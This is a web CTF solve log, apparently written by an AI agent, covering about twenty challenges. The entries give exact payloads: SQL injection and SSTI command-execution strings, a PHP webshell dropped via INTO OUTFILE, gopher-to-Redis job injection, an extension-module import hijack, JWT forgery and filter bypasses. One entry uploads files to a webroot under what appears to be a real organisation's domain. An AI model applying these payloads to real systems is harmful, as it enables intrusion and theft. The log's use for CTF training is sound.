# web-ctf solve log

Bank a lesson the moment each flag drops (SKILL.md §7). Newest first.

## Template
```
### <event> — <challenge>   (<points>)
- class:   STORED | EXECUTED | GATED | LEAKED
- stack:   <server header / language / framework / DB>
- sink:    <the injectable/trusted input>
- filter:  <blocklist/WAF behavior, or none>
- crack:   <the technique that worked, one line>
- new:     <what was novel or cost time>
- takeaway:<the reusable rule — also folded into reference/playbooks/scripts>
- time:    <first-look → flag, e.g. "9m"; note the single biggest time-sink>
- solve:   <path to solve.py>
```

---

### MCSC2026 - Courier Loop
- class:   STORED/internal page read via SSRF redirect bypass
- stack:   Werkzeug/3.1.8 Python/3.12.13
- sink:    `POST /fetch` validates the starting hostname, then follows redirects and returns the fetched note
- filter:  starting hostname must be `noticeboard`; redirect target is not revalidated
- crack:   Submitted `http://noticeboard:5000/notice/forward?to=http://127.0.0.1:5000/internal/dispatch`. The courier accepted the departure host, followed the noticeboard forwarding slip, and fetched the loopback-only dispatch page.
- new:     The operations manual gave both moving parts: open redirect syntax and exact internal URL. No scanning needed; just chain them.
- takeaway:If an SSRF sink validates only the initial URL and follows redirects, any open redirect on an allowlisted host becomes a pivot to internal services. Revalidate final URL after every redirect or disable redirect-following.
- time:    ~7m; biggest time-saver was reading `/noticeboard` before probing endpoints.
- flag:    `MCSC2026{the_@llowlist_checked_only_Departures}`
- solve:   `~/.agents/skills/web-ctf/solves/courier-loop.py`
### picoCTF 2019 - Java Script Kiddie   (fickle-tempest instance)
- class:   LEAKED / client-side encoding
- stack:   static HTML/JavaScript plus `/bytes` endpoint
- sink:    `assemble_png()` rotates each of 16 byte columns by one digit of a user-supplied key before rendering a PNG data URL
- filter:  none; the challenge is a shuffled PNG/QR reconstruction problem
- crack:   Derived per-column key candidates from the PNG magic/IHDR bytes, pruned ambiguous digits by validating full PNG chunk CRCs, then decoded the QR.
- new:     Header bytes alone left four candidate keys; full PNG CRC validation selected `1625882204269635` without visual guessing.
- takeaway:For client-side byte shuffles, combine file-format magic bytes with chunk/CRC structure to turn key recovery into a small constraint problem before image decoding.
- time:    ~15m; biggest time-sink was initially taking the first matching shift for repeated zero header bytes.
- flag:    `picoCTF{234446682bd071682ddd41d241ad24a0}`
- solve:   `~/.agents/skills/web-ctf/solves/picoctf-javascript-kiddie.py`
### picoCTF 2019 - picobrowser   (fickle-tempest instance)
- class:   GATED
- stack:   simple web app; flag route gated by request header
- sink:    `GET /flag` checks the `User-Agent` header
- filter:  rejects non-`picobrowser` user agents and reflects the supplied agent in the error
- crack:   Requested `/flag` with `User-Agent: picobrowser`.
- new:     The home page is ungated; the header check only happens on `/flag`.
- takeaway:When a challenge names a browser/client, try exact `User-Agent` spoofing on the protected route before looking for deeper bugs.
- time:    ~4m; biggest time-sink was first checking `/` instead of following the `/flag` route.
- flag:    `picoCTF{p1c0_s3cr3t_ag3nt_fba5c48f}`
- solve:   `~/.agents/skills/web-ctf/solves/picoctf-picobrowser.py`
### picoCTF 2023 - More SQLi   (saturn instance)
- class:   GATED
- stack:   PHP/7.4.3-4ubuntu2.19, SQL-backed login
- sink:    `POST /` password field interpolated into `SELECT id FROM users WHERE password = '<password>' AND username = '<username>'`
- filter:  none observed; the app leaks the constructed SQL query on failure
- crack:   Injected the password field with `' OR 1=1-- -`, making the password predicate true and commenting out the remaining username predicate.
- new:     Username-side injection produced a 500, while password-side injection matched the query order and returned the flag directly in the login response.
- takeaway:When a leaked login query evaluates `password` before `username`, inject the earlier field so the SQL comment removes the later predicate cleanly. Keep the payload in `solve.py` instead of inline WSL shell quoting.
- time:    ~8m; biggest time-sink was checking username-side injection before using the leaked query order.
- flag:    `picoCTF{G3tting_5QL_1nJ3c7I0N_l1k3_y0u_sh0ulD_e3e46aae}`
- solve:   `~/.agents/skills/web-ctf/solves/picoctf-more-sqli.py`
### picoCTF - SSTI1   (rescued-float instance)
- class:   EXECUTED
- stack:   Werkzeug/3.0.3 Python/3.8.10, Flask/Jinja2
- sink:    `POST /` form field `content` is stored in the session and rendered as a template on `/announce`
- filter:  none observed
- crack:   Confirmed Jinja eval with `{{7*7}} -> 49`, then used `{{cycler.__init__.__globals__.os.popen('cat /challenge/flag').read()}}` to read the flag.
- new:     `/flag*` came back empty; picoCTF challenge container placed the flag at `/challenge/flag`.
- takeaway:For Flask/Jinja2 SSTI on picoCTF, check `/challenge/flag` after the usual `/flag*` paths; the app often runs from `/challenge` and stores challenge artifacts there.
- time:    ~10m; biggest time-sink was shell quoting through PowerShell/WSL, fixed by moving the payload into a Python solver.
- flag:    `picoCTF{s4rv3r_s1d3_t3mp14t3_1nj3ct10n5_4r3_c001_bdc95c1a}`
- solve:   `~/.agents/skills/web-ctf/solves/picoctf-ssti1.py`
### HTB — Cosmic Explorer / Space Explorer   (JSON parser differential)
- class:   GATED (action gate bypassed via front/back-end JSON key-parsing mismatch)
- stack:   Go net/http front (public :8080, forwards RAW body) → Flask/gunicorn internal (127.0.0.1:8081); FLAG in env
- sink:    `POST /execute` body `{"action":...}`. Go blocks `getSecureCode`, forwards raw body to Flask when `getcosmic`; Flask returns FLAG for `action=="getSecureCode"`.
- filter:  Go handler `switch requestData.Action` allow-lists `getcosmic`, hard-denies `getSecureCode` — but only guards the value IT parsed.
- crack:   **Go/Python JSON key-precedence differential.** Go `encoding/json` matches struct field `Action` (`json:"action"`) CASE-INSENSITIVELY and on duplicate keys the LAST wins; Flask `data['action']` is exact-case, first key. One body `{"action":"getSecureCode","Action":"getcosmic"}` → Go sees `getcosmic` (passes gate, forwards raw body verbatim), Flask sees `getSecureCode` (leaks flag). No encoding/infra needed.
- new:     The whole challenge is the Go proxy forwarding the *unmodified* body it validated — classic "validate one parse, forward another." Go's json quirks (case-insensitive keys + last-duplicate-wins) are the exact lever; Python dict is case-sensitive + first-wins, so the two disagree on the same JSON.
- takeaway:**When a front-end proxy validates a parsed field then forwards the RAW body to a differently-implemented back-end, exploit their parser disagreements.** Go `encoding/json`: keys case-INsensitive, duplicate keys → LAST value binds to the struct field. Python/Flask dict: case-Sensitive, duplicate keys → FIRST value. So `{"action":"EVIL","Action":"SAFE"}` shows Go `SAFE`, Python `EVIL`. Whenever you see one language parse+gate JSON and forward the same bytes to another language, try duplicate/case-variant keys to split the value. Folded into reference/bug-classes.md + reference/gotchas.md.
- flag:    HTB{C0SM1C-BYP4SS}
- solve:   ~/web-chall/space_explorer/solve.py

### HTB — Offlinea   (SSRF → format-string → JWT)
- class:   STORED (flag = `secrets` row `oldest_user_of_bartender`, returned only by internal `/bartender`)
- stack:   PHP 8.2 front (`bartender.php`, public :8000) → forwards RAW query string to internal Flask on 127.0.0.1:5000 (Werkzeug), which drives headless Chrome to screenshot a URL→PDF; SQLite; PyJWT
- sink:    Flask `/generate?url=` (Chrome `driver.get(url)`, stores url in `history`); `/logs` renders history via `history_1.format(logify=logify)`; `/bartender` needs admin JWT
- filter:  PHP `no_way_trick_me()`: blocks private IPs (`gethostbyname`+range check), requires curl 200, scheme http/https, and `preg_match('/[{}]/')`. Flask `is_request_safe()`: dnspython vs 8.8.8.8 requiring `TTL>=40`. Flask `check_equiv(current_url,url)`: final Chrome URL must equal submitted url (kills redirect SSRF).
- crack:   **HPP proxy desync** — PHP `$_GET['url']` = LAST value, Werkzeug `request.args.get('url')` = FIRST. Send `url=<payload>&url=http://example.com/`: PHP validates only `example.com` (public, 200 → passes every filter incl. `{}`), Flask uses the payload. Hand Flask a **literal** `http://127.0.0.1:5000/...` → `is_request_safe` returns True on the `ipaddress.ip_address()` fast-path *before any DNS/TTL logic*. (1) plant `http://127.0.0.1:5000/?q={logify.__globals__[app].config[SECRET_KEY]}` into `history` (braces smuggled past PHP by HPP; Flask stores the url; `check_equiv` passes since current_url==submitted). (2) render `/logs` → `.format()` substitutes the leaked 64-hex `SECRET_KEY` into the page → exfil via the public `results-<t>.pdf`. (3) forge `{"is_admin":true}` HS256 JWT with the hex-string key. (4) render `/bartender?token=…` → PDF → flag.
- new:     I tunnel-visioned HARD. Saw `dnspython`+`TTL>=40`+PHP private-range filter and built a whole multi-A DNS-rebinding server + IPv6-mapped-localhost battery — ALL of it a decoy. The intended path is trivial: HPP shows the validator (PHP) a safe URL while the sink (Flask) gets a raw localhost literal, and `is_request_safe` allow-lists literal IPs. Cost the most time by far. Also: peek_website screenshots regardless of HTTP status, so the plant URL can be any path (even a 404 `/?q=`) — it only needs `current_url==url` for `check_equiv` and to land the row in `history`.
- takeaway:**When a front-end proxy forwards a raw query string to a back-end and they disagree on duplicate-param precedence (PHP=last, Werkzeug/Flask/Express-qs=first), HPP lets you satisfy the front-end validator with a decoy value while feeding the real sink anything — including a raw `127.0.0.1`.** Before building DNS-rebinding infra, ALWAYS check whether the inner SSRF filter accepts a literal loopback IP directly (`ipaddress.ip_address()` / IP-literal fast-paths return early, skipping TTL/rebind defenses). Anti-rebinding machinery on the *inner* service is meaningless if you can bypass the *outer* validator entirely. Folded into reference/gotchas.md + reference/bug-classes.md (SSRF) + playbooks/methodology.md.
- flag:    `HTB{75fe7211687b729c95f5f52576afd13c}`
- solve:   ~/web_offlinea/exploit/solve.py

### HTB — Magical Palindrome
- class:   GATED / EXECUTED (JS type-confusion on a validation gate)
- stack:   Node 20 + Hono (`@hono/node-server`) behind nginx; flag read from /flag.txt at boot, returned by `POST /`
- sink:    `POST /` JSON body `{palindrome}` → `IsPalinDrome()`; `palindrome` is `c.req.json()` so it need NOT be a string
- filter:  nginx `client_max_body_size 75` — body capped at 75 bytes, so a literal ≥1000-char string is impossible (the whole point)
- crack:   pass an OBJECT. Set `length:"1000"` (a STRING): `"1000" < 1000` coerces to `1000<1000`==false → bypasses the length gate with no long value. `Array("1000").keys()` yields ONLY index 0 (Array() with a single non-number arg = 1-element array), so the loop runs once, comparing `string[0]` vs `string["1000"-1]`==`string[999]`. Set `"0"` and `"999"` to the same string. Payload: `{"palindrome":{"length":"1000","0":"a","999":"a"}}` (50 B)
- new:     two stacked JS coercion quirks in one gate — (1) string vs number `<` coerces the string, letting a fake `.length` pass a numeric check; (2) `Array(x)` with a non-number `x` builds `[x]` (length 1), NOT a sparse array — so `Array(string.length).keys()` collapses the "iterate every index" loop to a single iteration. The tight `client_max_body_size` is the tell that a compact non-string type is the intended path.
- takeaway:when a length/count gate feeds `Array(n).keys()` or similar, a STRING length both (a) survives numeric `<` comparisons and (b) makes `Array()` build a 1-element array — collapsing full-scan loops to index 0. Any `req.json()` value that's typed as a string in code but not enforced ⇒ try object/array to forge `.length` + numeric indices. A suspiciously small body-size limit points at a type-confusion, not a brute payload.
- flag:    `HTB{Lum0s_M@x!ma}`
- solve:   ~/web_magical_palindrome/solve.py

### BroncoCTF — The Forbidden Archives   (496)
- class:   STORED (secret DB row hidden by `is_secret=1`)
- stack:   Werkzeug/3.1.8 Python/3.14.6 (Flask) + SQLite
- sink:    `?search=` → `SELECT title,author,description FROM books WHERE (title LIKE '%X%' OR author LIKE '%X%' OR description LIKE '%X%') AND is_secret=0`
- filter:  case-specific keyword strip — removed exact-case `union`/`select` and the substring `or`; mixed case slipped through
- crack:   UNION SQLi. Closed the paren (`')`), used mixed-case `UnIoN SeLeCt` to dodge the filter, avoided the `author` column (contains `or`), dumped `WHERE is_secret=1`
- new:     `near "UNION": syntax error` (not a count error) = injection is inside `(...)` from a multi-column LIKE; and `orld`→a book with no "orld" in the title = it matched a *hidden* column
- takeaway:paren-wrapped LIKE ⇒ close the paren before UNION; case-sensitive filter ⇒ mixed-case keywords; never type the stripped substring (skip columns containing it). Folded into reference/gotchas.md, reference/filter-bypass.md, playbooks/sqli.md.
- flag:    `bronco{y0u_d3f3@t3d_th3_h1gh_c0unc1l}`
- solve:   ~/solver/forbidden_archives/solve.py

### HTB — Secure Notes (SecNotes)
- class:   GATED (flag env served only to loopback) via EXECUTED (server-side prototype pollution)
- stack:   Node 21 + Express 4 + Mongoose 7.2.4 + MongoDB; static HTML/JSON only (NO template engine)
- sink:    `POST /update` → `Note.findByIdAndUpdate(noteId, req.body)` — the entire JSON body is the update doc (CVE-2023-3696)
- filter:  none, but Mongoose `strict:true` drops unknown plain fields → had to use an update OPERATOR, not plain `__proto__` key
- crack:   MongoDB `$rename` operator writes to `__proto__`. Seed a note with title="127.0.0.1", content="IPv4", then `$rename` title→`__proto__._peername.address`, content→`__proto__._peername.family`. Pollutes `Object.prototype._peername={address:"127.0.0.1",family:"IPv4"}`. `/flag`'s `req.connection.remoteAddress` is derived from the socket's `_peername`, so the loopback check now passes.
- new:     the canonical CVE-2023-3696 RCE gadget needs EJS — ABSENT here. The real gadget is a pure-Node one: Node builds `socket.remoteAddress` from `_peername`, and polluting `Object.prototype._peername` spoofs the client IP. No RCE, no SSRF — pollution alone flips a `remoteAddress===127.0.0.1` gate. Also: `$rename` (not a plain `__proto__` body key) is what survives Mongoose strict-mode and reaches the prototype.
- takeaway:when a Node app gates on `req.connection.remoteAddress`/`req.socket.remoteAddress` and you have prototype pollution, forget EJS — pollute `Object.prototype._peername.{address,family}` to forge loopback. For Mongoose update-body PP under strict schemas, reach the proto via the `$rename` operator (`$rename:{field:"__proto__.x.y"}`), seeding the field's value first. "Flag served only to 127.0.0.1 + no SSRF endpoint" ⇒ look for a socket-property pollution gadget, not RCE.
- flag:    `HTB{m0ng00s3_pr0t0typ3_p0llus10n_c0mb1n3d_w1th_1nt3rn4l_n0d3_g4dg3ts!}`
- solve:   ~/web_secure_notes/solve.py

## Bobby's Bistro (HTB) — Flask/Chameleon, JWKS hijack → admin → SSTI
- class:   GATED (JWT/admin) + EXECUTED (Chameleon SSTI), entry via STORED (SQLi) + arbitrary file write
- stack:   Flask 3.1 / Werkzeug 3.1.4 / chameleon_flask (Chameleon 4.6) / PyJWT RS256 with file:// PyJWKClient / SQLite
- chain:   register+login → SQLi in /profile (`text("token='{}'".format(token))`, inject `' OR role='admin' -- -`) to leak admin user_id → path-traversal upload in /api/chat-messages (`file.save(UPLOADS_DIR+"/"+file.filename)`, filename UNsanitized) to overwrite `../static/.well-known/jwks.json` with OUR RSA public JWK → forge RS256 admin JWT offline (matching kid) since verify_token re-reads that jwks file every call → admin-only /api/announcements Chameleon SSTI → read /flag.txt.
- crack:   SSTI filter strips `$ # { } " _ .` AFTER markdown. Chameleon still executes TAL attributes in raw HTML (markdown passes raw HTML through): `<b tal:content='python: str(list(open(chr(47)+chr(102)+...+chr(116))))'>x</b>`. Build "/flag.txt" entirely from chr() so no literal `.`/quote/`_`/`{}` appears; single-quote the attribute (double quotes are filtered). `res` is stored as every user's announcement content → read back from the `data-announcement="..."` attr on /announcements.
- new:     (1) RS256→HS256 algo confusion is DEAD here because verify uses `algorithms=[signing_key.algorithm_name]` and the JWK carries `alg:RS256` → pinned. The winning move against a file://-backed PyJWKClient is to OVERWRITE the jwks file (public key) via an unrelated file-write primitive, then sign with your own private key — no confusion needed. (2) Werkzeug 3.1.4 does NOT strip directory components from multipart `filename`; `../` traversal in the upload name lands. (3) Time-sink: a SHARED/poisoned instance had signing kid ≠ served jwks kid (a prior solver's traversal write to keys/private_key.json left jwks stale) → verify_token fails for EVERYONE, every authed endpoint 401/302, unsolvable. Diagnosed by comparing token header kid vs served jwks kid; fix required a real container respawn (app restart re-runs setup_auth to regenerate a matching pair). Always kid-diff first when a fresh login 302s.
- takeaway:file:// / local-file JWKS + ANY arbitrary file write = trivial admin forgery (overwrite the public JWKS, sign with your key) — more reliable than alg-confusion when `alg` is pinned. For Chameleon SSTI behind a char blocklist, reach TAL via raw HTML and rebuild all banned chars with chr(). When a just-issued token fails auth, diff `token.header.kid` against the served jwks kid before assuming your exploit is wrong — a poisoned key pair means "reset the box", not "fix the payload".
- flag:    HTB{fcfe3f822f163367a72471fc86a1f3bb}
- solve:   ~/web_bobbys_bistro/solve.py

## Phantom Ledger (UITCTF) — Flask, LEAK→SSRF→JWT-forge→SSTI 4-link chain
- class:   LEAK (changelog map) → SSRF (open-redirect filter bypass) → GATED (JWT key leak + forge) → EXECUTED (Jinja2 SSTI past deny-list)
- stack:   Werkzeug/3.1.8 Python/3.12.13 (Flask) on Render; HS256 JWT auth cookie; loopback diag agent on :9001
- chain:   robots.txt→/ops/changelog (plaintext) narrates the whole app: fetcher behind auth, "URL policy runs BEFORE transport client", "redirects stay enabled for vendor compatibility", diag agent on loopback:9001, preview deny-list. → register/login (role=user, kid=user-v1). → `POST /api/v1/attachments/import {url}` blocks `127.0.0.1` ("non-public destinations are blocked") but the leaked same-origin open-redirect `/out?next=<abs>` (in static/app.js) is host-allowed, and the redirect-enabled client follows it to loopback → hit `http://127.0.0.1:9001/debug/runtime` → leaks `{algorithm:HS256, kid:ops-v3, mask_derivation:SHA256(release), release:2026.07-ops3, masked_key_b64:...}`. → real key = masked XOR SHA256(release), mask CYCLED over full 43 bytes. Forge `{role:admin}` with header `kid=ops-v3` → /admin unlocks the "report preview laboratory" (Jinja2). → SSTI RCE past deny-list → read `/app/private/flag.txt` as root.
- filter:  SSTI substring deny-list: `__ globals builtins import os popen class mro system open read cat / flag` (each returns `{"error":"...","rule":"<hit>"}`, which is a free oracle — it NAMES the matched substring). Everything else (`attr eval exec base init request config lipsum cycler ~` string concat) allowed.
- crack:   `os` is already in `jinja2.utils` module globals → no class-hierarchy walk. `{{ (lipsum|attr("_"*2~"glo"~"bals"~"_"*2))["o"~"s"]|attr("po"~"pen")("cd private; head *")|attr("re"~"ad")() }}`. Every banned token rebuilt by `~` concat so no literal appears. Command string dodges the SAME deny-list: `/`→`cd private` (relative), `cat`→`head`, `flag`→glob `*`.
- new:     (1) The `rule` field in a filter's reject message is a gift — it echoes exactly which substring tripped, so you map the entire blocklist in one pass instead of guessing. (2) Deny-list applied to BOTH the template AND the shell-command string it produces — had to fragment/avoid banned words twice (`os`/`popen`/`read` in template via `~`; `/`, `cat`, `flag` in the command via `cd`+`head`+glob). (3) XOR-masked key: the mask (SHA256=32B) was CYCLED to cover the full 43-byte key, not truncated — the tell was that cycling produced a fully-printable ASCII key while truncating didn't. Printable-decode = right derivation. (4) Per-role `kid` (user-v1 vs ops-v3) = separate keys; a forged token must carry the kid whose key you actually hold, else silent 302-to-login.
- takeaway:When an app's changelog/robots/notes read like a narration, treat each line as a chained hint and solve in that order. SSRF host-allow-list + "redirects supported" = same-origin open redirect is the bypass (validate host, follow to loopback). A reject message that names the matched rule = free blocklist map; enumerate then fragment with string concat (`"a"~"b"`, `"_"*2`). Remember the filter hits your generated shell command too — swap `cat`→`head/tac/nl/od/grep`, drop `/` with `cd`, drop `flag` with a glob. Masked signing keys: try mask-cycled before truncated; printable ASCII confirms. Folded into reference/gotchas.md, reference/filter-bypass.md, reference/bug-classes.md.
- flag:    UITCTF{ph4nt0m_l3dg3r_r3d1r3ct_ch41n_m4st3r}
- solve:   ~/.claude/skills/web-ctf/solves/phantom-ledger.py

## interstellar (HTB) — SSRF → localhost-gated 2nd-order SQLi → INTO OUTFILE RCE
- class:   EXECUTED (SQLi→RCE), chained through GATED (localhost-only editName) via SSRF
- stack:   PHP 7.0 / Apache / MariaDB / Smarty. Flag at /<openssl rand -hex 8>_flag.txt (random name ⇒ RCE mandatory, no blind file-read).
- sink:    MySQL stored proc searchUser: SET @sql=CONCAT('...WHERE name = \'',name,'\''); PREPARE; EXECUTE — dynamic SQL on session `name`.
- filter:  register.php strips name to [a-zA-Z0-9] → can't inject at signup. editName has NO filter but is REMOTE_ADDR==127.0.0.1 gated. So injection is 2nd-order and localhost-only.
- crack:   SSRF in communicate.php reaches the localhost gate. Validator: filter_var(URL) + preg_match('/motherland\.com$/', parse_url(host)). Bypass = `0://127.0.0.1:80,motherland.com:/` → parse_url host = "127.0.0.1:80,motherland.com" (regex MATCHes suffix) but curl connects to 127.0.0.1. curl forwards our PHPSESSID + POSTFIELDS(data[]) → POST /?action=edit with data[new_name]=<SQLi> sets our name. Then GET / triggers searchUser: `' UNION SELECT 0x3c3f...,2,3,4,5 INTO OUTFILE '/var/www/html/x.php'-- -` (5 cols) drops `<?php system($_GET[0]);?>`. RCE → `cat /*_flag.txt`.
- new:     (1) parse_url comma trick: `0://HOST,SUFFIX:/` — everything up to the first `,` (plus `:port`) is what curl dials, but parse_url keeps the whole `HOST:port,SUFFIX` as `host`, so an END-anchored regex passes while the connection goes to HOST. Non-http scheme `0://` still validates. (2) CURLOPT_URL was set to parse_url['host'] only (no scheme/path) — curl defaults to http:// and strips the `,SUFFIX` cruft, dialing the leading IP. (3) SSRF that forwards BOTH the session cookie AND a controllable POST body is an auth-context pivot: it turns a localhost-only feature (editName) into an attacker-reachable one WITHOUT stealing creds. (4) INTO OUTFILE writes as the mysqld system user which here had FILE + webroot write (root-run mysqld_safe) — dropping into /var/www/html gave instant PHP exec.
- wasted:  ~15 min assuming `*.motherland.com` DNS-rebinds to loopback (it's a real 3rd-party domain, NXDOMAIN on subs, 1s CURLOPT_TIMEOUT killed lookups). The bypass was a pure parse_url/curl-disagreement one-liner, not infra. Reinforces SKILL §1 "complexity trap": prove the cheap parser-confusion bypass dead BEFORE building rebinding.
- takeaway:When a host allow-list uses END-anchored regex on parse_url['host'] and the sink hands only the host to curl, try `scheme://REAL_TARGET:port,ALLOWED_SUFFIX:/` — parser disagreement routes the connection to REAL_TARGET while the regex sees the suffix. If SSRF forwards your cookie+body, use it to reach REMOTE_ADDR==127.0.0.1 admin/edit gates as yourself (2nd-order injection vector when the direct input path is filtered). Random flag filename in Dockerfile = RCE required; INTO OUTFILE webshell to webroot beats it. Folded into reference/bug-classes.md (SSRF parse_url comma bypass) + reference/gotchas.md (complexity-trap reminder).
- time:    ~20m first-look→flag, but ~15m of it WASTED on the DNS-rebind theory (dig/nslookup/PHP candidate harness against a bypass the source stated outright). Whitebox chain was readable in ~2m. Fix: SKILL §0.5 whitebox-one-shot + filter-bypass.md parse_url table make it a lookup, not research.
- flag:    HTB{P3rtf3ct_c0mb1nation_t0_re4ch_th3_g4l4xY}
- solve:   ~/.claude/skills/web-ctf/solves/interstellar.py  (also copied to the challenge dir)

## lazy-admin-2 — unauthenticated arbitrary file upload to webroot (ColdFusion/IIS)
- class:   GATED→WRITE (drop yourteam.html to webroot, then DM URL to @ctfticket_bot; admin visits = points). Pattern of the "Lazy Admin" series: get your page onto their host, then request the flag from the admin like #1's XSS+DM.
- stack:   Adobe ColdFusion (CFID/CFTOKEN, JSESSIONID=...cfusion) on Microsoft-IIS/10.0 + PleskWin. Webroot C:\inetpub\vhosts\injuryfree.org\httpdocs\ (leaked by the upload page's own error).
- sink:    POST /admin/file_upload.cfm — multipart `filename` field written straight to webroot, NO extension/content-type filter (html, cfm, anything). form `folder`="" targets httpdocs root; query `RecordId` must merely be DEFINED (page throws `RECORDID is undefined` at file_upload.cfm:22 otherwise — but that error renders AFTER the cffile write, so the file lands anyway). Unauthenticated.
- crack:   requests.post(BASE+"/admin/file_upload.cfm", params={"RecordId":"x"}, data={"folder":"","submit":"upload file"}, files={"filename":(name,bytes,"text/html")}). 200 + error page, but GET /name.html returns your content. Verified with a marker string.
- new:     (1) ColdFusion serves HTTP 200 with a "TemplateNotFoundException: File not found" body for MISSING .cfm — so every path I hand-probed returned 200 and looked "alive." That made manual filename guessing worthless: 200≠exists on CF. The real existence test is content (form vs stack-trace), and the way to FIND the endpoint is dir fuzzing with a wordlist, not autocompleting names from memory. (2) A CF error that fires *after* the side effect still completes the side effect — a 500/undefined-var page does NOT mean the upload failed; always verify by fetching the artifact. (3) The error page leaks the absolute webroot path (inetpub\vhosts\...\httpdocs) — useful if you need INTO OUTFILE / cfm shell placement.
- wasted:  ~30+ min hand-guessing dozens of upload/gallery paths (/upload.cfm, /gallery/upload.cfm, FCKeditor connectors — all IIS-403 or CF-404-as-200) instead of running ffuf/feroxbuster against /admin/ with a real wordlist. `/admin/file_upload.cfm` was one directory-fuzz away the entire time. Also chased FCKeditor (installed: browser.html=200) down a dead end because its connectors were 403 at the IIS layer.
- takeaway:When a challenge clearly PLANTED a tool (sample artifact exists, you must produce a sibling artifact), FUZZ THE DIRECTORY with a wordlist — do not hand-guess filenames, especially on ColdFusion/IIS where 200 is meaningless (CF returns 200 for missing .cfm). Verify uploads by fetching the file, not by the POST status/body — CF throws a post-write error page that looks like failure. Reject-message and error pages leak absolute webroot paths on Plesk/IIS. Folded into reference/gotchas.md.
- time:    long — dominated entirely by refusing to fuzz. First-look→endpoint would've been ~3 min with `feroxbuster -u BASE/admin/`. Lesson banked hard.
- flag:    N/A on this box (points auto-awarded by admin bot after visiting the uploaded URL) — deliverable is the uploaded team page.
- solve:   ~/.claude/skills/web-ctf/solves/lazy-admin-2.py

## NextPath � local/remote HTB-style
- class:   STORED (flag file at `/flag.txt`)
- stack:   Next.js 13 API route on Node 18; Docker copies `flag.txt` to `/flag.txt`
- sink:    `GET /api/team?id=` -> `path.join("team", query.id + ".png")` -> `fs.readFileSync(filepath.slice(0,100))`
- filter:  `ID_REGEX = /^[0-9]+$/m`, then `query.id.includes("/") || query.id.includes("..")`
- crack:   Duplicate `id` params make `query.id` an Array. `RegExp.test(array)` coerces to comma-joined text, so `id=1%0A&id=<traversal>` passes the multiline numeric regex. `Array.includes("/")` and `Array.includes("..")` check exact elements, not substrings, so the traversal element passes. Tune `path.join(...).slice(0,100)` with `/proc/<pid>/root/...` aliases so the appended `.png` is sliced away.
- new:     The path suffix was a length puzzle. Plain `/flag.txt` missed the 100-byte alignment; `/proc/18/root/proc/18/root/flag.txt` hit it for the standard Next Docker process layout.
- takeaway: Node/Next duplicate query params can split validation semantics: regex sees `array.toString()`, but `array.includes()` is exact membership. For `path + suffix` then fixed `slice`, model path normalization exactly and tune with symlink aliases like `/proc/<pid>/root`.
- time:    ~35m; biggest sink was trying to remove `.png` before modeling the 100-byte truncation.
- flag:    `HTB{tr4v3r51ng_p45t_411_th3_ch3ck5...t4sk_w3ll_d0ne!}`
- solve:   `~/.agents/skills/web-ctf/solves/nextpath.py`

## ScreenCrack (HTB) - cURL gopher SSRF to Redis queue job injection
- class:   EXECUTED (queued job command injection) through SSRF
- stack:   Laravel 10.6 / PHP 8.1 / Apache / Redis queue. Docker copies flag to `/flag`.
- sink:    `/api/get-html` validates `parse_url($site)['host']` as a DNS-backed domain, then sends the full URL to cURL with no scheme restriction. `gopher://127.0.0.1.nip.io:6379/_...` passes validation and reaches local Redis.
- filter:  Local/private IPs are blocked only when the parsed host is a literal IPv4. DNS resolution results are not checked, so `127.0.0.1.nip.io` bypasses it.
- crack:   Push a forged Laravel Redis queue payload to `laravel_database_queues:default`. The payload unserializes `App\Jobs\rmFile` with `App\Message\FileQueue.uuid = "x;cat /flag>/www/public/src/<name>.txt;#"` and `ext = "txt"`. When the worker handles it, `deleteFile()` runs `system("rm ".$filepath)`, executing the injected `cat`.
- new:     Laravel's queue worker was configured with `--sleep=600`, so valid jobs may sit for up to ten minutes. Use `LPUSH` to put the malicious job at the front and include normal payload metadata (`id`, `attempts`) plus a `:notify` marker.
- wasted:  Time went to Redis queue prefix/worker timing. Direct Redis webroot write failed because Redis 7 blocked protected `CONFIG SET dir/dbfilename`; Spatie Ignition existed but runnable solutions were disabled by middleware.
- takeaway: In Laravel Redis-queue SSRF chains, inspect `KEYS *` and Laravel's own queued payloads before forging. Predis prefixes often create keys like `laravel_database_queues:default`; use `LPUSH` for front-of-queue placement when `queue:work --sleep` is long. Queue cleanup jobs can become command injection if serialized object fields rebuild shell command paths.
- time:    ~45m; biggest sink was assuming immediate queue execution and initially pushing to the unprefixed key.
- flag:    HTB{my_j0b_qu3u3_h4s_h0l3s}
- solve:   `~/.agents/skills/web-ctf/solves/screencrack.py`

## Resizer (HTB) - path traversal upload to Pillow olefile import hijack
- class:   EXECUTED (Python extension import) through arbitrary file write
- stack:   Flask 3 / Python 3.12 / Pillow 10.2 / gunicorn. Flag at `/app/flag.txt`.
- sink:    `/resize` uses `file.filename` directly in `os.path.join('uploads', filename)` and later returns a resized path derived from the same attacker-controlled string.
- filter:  Only blocks filenames containing `.py` or `.pyc`; `.abi3.so` is allowed, and `../` traversal is not sanitized.
- crack:   Upload `../olefile.abi3.so` to write `/app/olefile.abi3.so`. Pillow plugin probing imports top-level `olefile`; Python import precedence loads the malicious extension from `/app`. Module init copies `/app/flag.txt` to `/app/olefile.abi3_resized.so`, which Flask then returns as the computed resized output.
- new:     ABI3 extension modules are a clean bypass for `.py` blacklists and work across CPython minor versions when built with `Py_LIMITED_API`.
- wasted:  Minimal because a writeup was provided; still verified source to catch the actual `utils.resizer -> utils.helpers` path.
- takeaway: For Flask/Pillow upload challenges, path traversal into the app working directory can become import hijack through optional Pillow dependencies (`olefile` via FPX/MIC plugins). If `.py` is blocked, consider native extension suffixes such as `.abi3.so`; make the import side effect write to the exact file the app will later return.
- time:    ~10m; biggest time saver was using the provided chain and only validating endpoint/runtime details.
- flag:    HTB{ca813f1fe5bd5778ced422bbcdb3dd4b}
- solve:   `~/.agents/skills/web-ctf/solves/resizer.py` plus payload source `solves/resizer_olefile.c`

## 2026-07-23 - NecroNet PowerGrid / HTB Editor

- class: GATED secure-coding patch.
- stack: Node/Express app managed through the HTB Editor API.
- sink: `utils/db.js::writeUsers()` serialized user records as `username|sha256(password)|role` lines in `users.txt`.
- filter: none initially; `addUser()` accepted usernames containing `|` and CR/LF, so registration could inject a second line with `admin` role.
- technique: patched the data boundary with a strict username allowlist (`^[A-Za-z0-9_]{3,32}$`), role allowlist, and parser-side rejection of unsafe stored records; pushed the patch through `/api/delete` + `/api/create-file`, restarted, and verified.
- time: ~21m; biggest time-sink was discovering that the editor has no HTTP update endpoint and that file edits are either create/delete or Socket.IO autosave.
- takeaway: Flat-file user stores need delimiter-safe encoding or strict field validation at both write and read time. Rejecting CR/LF and separators at registration blocks record injection; read-side validation also neutralizes already-poisoned rows.
